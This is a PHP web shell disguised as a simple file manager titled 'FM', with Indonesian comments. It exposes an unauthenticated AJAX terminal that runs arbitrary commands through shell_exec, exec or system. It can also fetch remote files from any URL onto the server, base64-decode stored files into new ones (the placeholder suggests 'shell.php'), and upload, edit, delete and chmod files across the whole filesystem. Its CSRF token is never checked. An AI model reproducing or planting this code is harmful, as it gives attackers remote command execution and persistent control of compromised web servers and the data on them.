<?php
// Paksa tampilkan error biar ketahuan (sementara)
@ini_set('display_errors', 1);
@error_reporting(E_ALL);

if (session_status() === PHP_SESSION_NONE) {
    @session_start();
}

$current_dir = str_replace('\\', '/', dirname(__FILE__));
define('FM_START_DIR', $current_dir);
define('FM_ROOT', '/');
define('FM_BACKUP_DIR', '.fm-backups');

// Ganti CSRF pakai mt_rand (jauh lebih ringan dan gak bakal hang)
function get_csrf() {
    if (empty($_SESSION['csrf'])) {
        $_SESSION['csrf'] = md5(uniqid(mt_rand(), true));
    }
    return $_SESSION['csrf'];
}

function h($s) { return htmlspecialchars((string)$s, ENT_QUOTES, 'UTF-8'); }

function sanitize_path($path) {
    $path = str_replace('\\', '/', trim($path));
    $path = preg_replace('#/+#', '/', $path);
    $parts = explode('/', $path);
    $new = array();
    foreach ($parts as $p) {
        if ($p === '' || $p === '.') continue;
        if ($p === '..') { array_pop($new); } else { $new[] = $p; }
    }
    return '/' . implode('/', $new);
}

function get_path($rel) {
    if ($rel === '') return FM_START_DIR;
    if (strpos($rel, '/') !== 0) $rel = FM_START_DIR . '/' . $rel;
    return sanitize_path($rel);
}

// Fungsi Exec tanpa loop berat
function run_cmd($cmd) {
    $out = '';
    if (function_exists('shell_exec')) { $out = @shell_exec($cmd . ' 2>&1'); }
    elseif (function_exists('exec')) { @exec($cmd . ' 2>&1', $lines); $out = implode("\n", $lines); }
    elseif (function_exists('system')) { ob_start(); @system($cmd . ' 2>&1'); $out = ob_get_clean(); }
    return trim($out);
}

$dir = isset($_GET['dir']) ? sanitize_path($_GET['dir']) : FM_START_DIR;
$base = get_path($dir);
if (!is_dir($base)) { $dir = FM_START_DIR; $base = FM_START_DIR; }

$msg = '';
$csrf = get_csrf();

// --- HANDLE AJAX TERMINAL ---
if (isset($_POST['cmd']) && isset($_POST['ajax'])) {
    header('Content-Type: application/json');
    $cmd = $_POST['cmd'];
    $cwd = $_POST['cwd'];
    $out = run_cmd('cd ' . escapeshellarg($cwd) . ' && ' . $cmd);
    echo json_encode(array('out' => $out, 'cwd' => $cwd));
    exit;
}

// --- HANDLE POST ACTIONS ---
if ($_SERVER['REQUEST_METHOD'] === 'POST' && !isset($_POST['ajax'])) {
    $action = isset($_POST['action']) ? $_POST['action'] : '';
    
    if ($action === 'upload' && !empty($_FILES['files']['name'][0])) {
        foreach ($_FILES['files']['tmp_name'] as $i => $tmp) {
            $name = basename($_FILES['files']['name'][$i]);
            @move_uploaded_file($tmp, $base . '/' . $name);
        }
        $msg = 'Uploaded successfully.';
    }
    elseif ($action === 'fetch_url' && !empty($_POST['url'])) {
        $url = $_POST['url'];
        $name = basename(parse_url($url, PHP_URL_PATH));
        if (!$name) $name = 'fetched_' . time() . '.txt';
        $content = @file_get_contents($url);
        if ($content !== false) {
            @file_put_contents($base . '/' . $name, $content);
            $msg = 'Fetched: ' . $name;
        } else {
            $msg = 'Fetch failed.';
        }
    }
    elseif ($action === 'decode') {
        $src = $base . '/' . basename($_POST['src']);
        $dst_name = basename($_POST['dst']);
        if (is_file($src)) {
            $data = @file_get_contents($src);
            $decoded = @base64_decode($data);
            if ($decoded !== false) {
                @file_put_contents($base . '/' . $dst_name, $decoded);
                $msg = 'Decoded to ' . $dst_name;
            }
        }
    }
    elseif ($action === 'mkdir') {
        @mkdir($base . '/' . basename($_POST['name']));
        $msg = 'Folder created.';
    }
    elseif ($action === 'newfile') {
        @file_put_contents($base . '/' . basename($_POST['name']), '');
        $msg = 'File created.';
    }
    elseif ($action === 'delete') {
        $t = $base . '/' . basename($_POST['target']);
        if (is_dir($t)) @rmdir($t); else @unlink($t);
        $msg = 'Deleted.';
    }
    elseif ($action === 'chmod') {
        @chmod($base . '/' . basename($_POST['target']), octdec($_POST['mode']));
        $msg = 'Permission updated.';
    }
    elseif ($action === 'save') {
        @file_put_contents($base . '/' . basename($_POST['file']), $_POST['content']);
        $msg = 'File saved.';
    }
}

// --- LIST FILES ---
$files = @scandir($base);
$dirs = array(); $list_files = array();
if ($files) {
    foreach ($files as $f) {
        if ($f === '.' || $f === '..' || $f === FM_BACKUP_DIR) continue;
        if (is_dir($base . '/' . $f)) $dirs[] = $f;
        else $list_files[] = $f;
    }
}
sort($dirs); sort($list_files);

$parent = dirname($dir);
if ($parent === $dir) $parent = null;

$edit_file = isset($_GET['edit']) ? $_GET['edit'] : '';
$edit_content = '';
if ($edit_file && is_file($base . '/' . $edit_file)) {
    $edit_content = @file_get_contents($base . '/' . $edit_file);
}
?>
<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<title>FM</title>
<style>
body{font-family:monospace;background:#111;color:#eee;margin:0;padding:20px}
a{color:#4fc1ff;text-decoration:none}a:hover{text-decoration:underline}
.box{background:#222;border:1px solid #333;padding:10px;margin-bottom:10px;border-radius:5px}
table{width:100%;border-collapse:collapse}td,th{padding:5px;border-bottom:1px solid #333;text-align:left}
input,button,textarea{background:#111;color:#eee;border:1px solid #444;padding:5px;border-radius:3px}
button{cursor:pointer;background:#333}button:hover{background:#444}
pre{background:#000;padding:10px;color:#4ec9b0;overflow:auto;max-height:300px}
.flex{display:flex;gap:10px;flex-wrap:wrap}
</style>
</head>
<body>

<div class="box">
    <strong>Location:</strong> <?=h($dir)?> | 
    <a href="?dir=<?=rawurlencode($parent)?>">[Up]</a> |
    <a href="?dir=<?=rawurlencode(FM_START_DIR)?>">[Start]</a> |
    <a href="?dir=/">[Root]</a>
    <?php if($msg): ?><br><span style="color:#5f5"><?=h($msg)?></span><?php endif; ?>
</div>

<div class="box">
    <div class="flex">
        <form method="post" enctype="multipart/form-data" style="display:flex;gap:5px;">
            <input type="hidden" name="action" value="upload">
            <input type="file" name="files[]" multiple>
            <button type="submit">Upload</button>
        </form>
        <form method="post" style="display:flex;gap:5px;">
            <input type="hidden" name="action" value="fetch_url">
            <input type="text" name="url" placeholder="URL Fetch" required>
            <button type="submit">Fetch</button>
        </form>
        <form method="post" style="display:flex;gap:5px;">
            <input type="hidden" name="action" value="mkdir">
            <input type="text" name="name" placeholder="New Folder" required>
            <button type="submit">Mkdir</button>
        </form>
    </div>
</div>

<!-- Terminal -->
<div class="box">
    <strong>Terminal:</strong>
    <div id="term" style="background:#000;height:200px;overflow:auto;padding:10px;font-family:monospace;margin-top:5px;color:#ccc"></div>
    <div style="display:flex;margin-top:5px;">
        <span style="padding:5px;color:#5f5;">$</span>
        <input type="text" id="cmd" style="flex:1;" placeholder="Type command..." onkeydown="if(event.key==='Enter') runCmd()">
    </div>
</div>

<table>
    <tr><th>Name</th><th>Size</th><th>Actions</th></tr>
    <?php if($parent !== null): ?>
    <tr><td><a href="?dir=<?=rawurlencode($parent)?>">..</a></td><td>-</td><td></td></tr>
    <?php endif; ?>
    
    <?php foreach($dirs as $f): ?>
    <tr>
        <td><a href="?dir=<?=rawurlencode($dir . '/' . $f)?>">📁 <?=h($f)?></a></td>
        <td>-</td>
        <td>
            <form method="post" style="display:inline" onsubmit="return confirm('Delete?')">
                <input type="hidden" name="action" value="delete">
                <input type="hidden" name="target" value="<?=h($f)?>">
                <button>Del</button>
            </form>
        </td>
    </tr>
    <?php endforeach; ?>

    <?php foreach($list_files as $f): ?>
    <tr>
        <td>📄 <a href="?dir=<?=rawurlencode($dir)?>&edit=<?=rawurlencode($f)?>"><?=h($f)?></a></td>
        <td><?=@filesize($base.'/'.$f)?> B</td>
        <td>
            <form method="post" style="display:inline" onsubmit="return confirm('Delete?')">
                <input type="hidden" name="action" value="delete">
                <input type="hidden" name="target" value="<?=h($f)?>">
                <button>Del</button>
            </form>
            <form method="post" style="display:inline">
                <input type="hidden" name="action" value="decode">
                <input type="hidden" name="src" value="<?=h($f)?>">
                <input type="text" name="dst" placeholder="shell.php" style="width:80px">
                <button>Decode</button>
            </form>
            <form method="post" style="display:inline">
                <input type="hidden" name="action" value="chmod">
                <input type="hidden" name="target" value="<?=h($f)?>">
                <input type="text" name="mode" value="0644" style="width:50px">
                <button>Chmod</button>
            </form>
        </td>
    </tr>
    <?php endforeach; ?>
</table>

<?php if($edit_file): ?>
<div class="box">
    <h3>Edit: <?=h($edit_file)?></h3>
    <form method="post">
        <input type="hidden" name="action" value="save">
        <input type="hidden" name="file" value="<?=h($edit_file)?>">
        <textarea name="content" style="width:100%;height:300px;"><?=h($edit_content)?></textarea>
        <br><button type="submit">Save</button>
    </form>
</div>
<?php endif; ?>

<script>
function runCmd() {
    var cmd = document.getElementById('cmd').value;
    if (!cmd) return;
    var term = document.getElementById('term');
    term.innerHTML += '<div><span style="color:#5f5">$</span> ' + cmd + '</div>';
    document.getElementById('cmd').value = '';
    
    var xhr = new XMLHttpRequest();
    xhr.open('POST', '', true);
    xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    xhr.onload = function() {
        try {
            var res = JSON.parse(xhr.responseText);
            term.innerHTML += '<div style="color:#aaa">' + (res.out || '') + '</div>';
            term.scrollTop = term.scrollHeight;
        } catch(e) { term.innerHTML += '<div style="color:red">Error parsing response</div>'; }
    };
    xhr.send('ajax=1&cmd=' + encodeURIComponent(cmd) + '&cwd=' + encodeURIComponent('<?=addslashes($base)?>'));
}
</script>
</body>
</html>
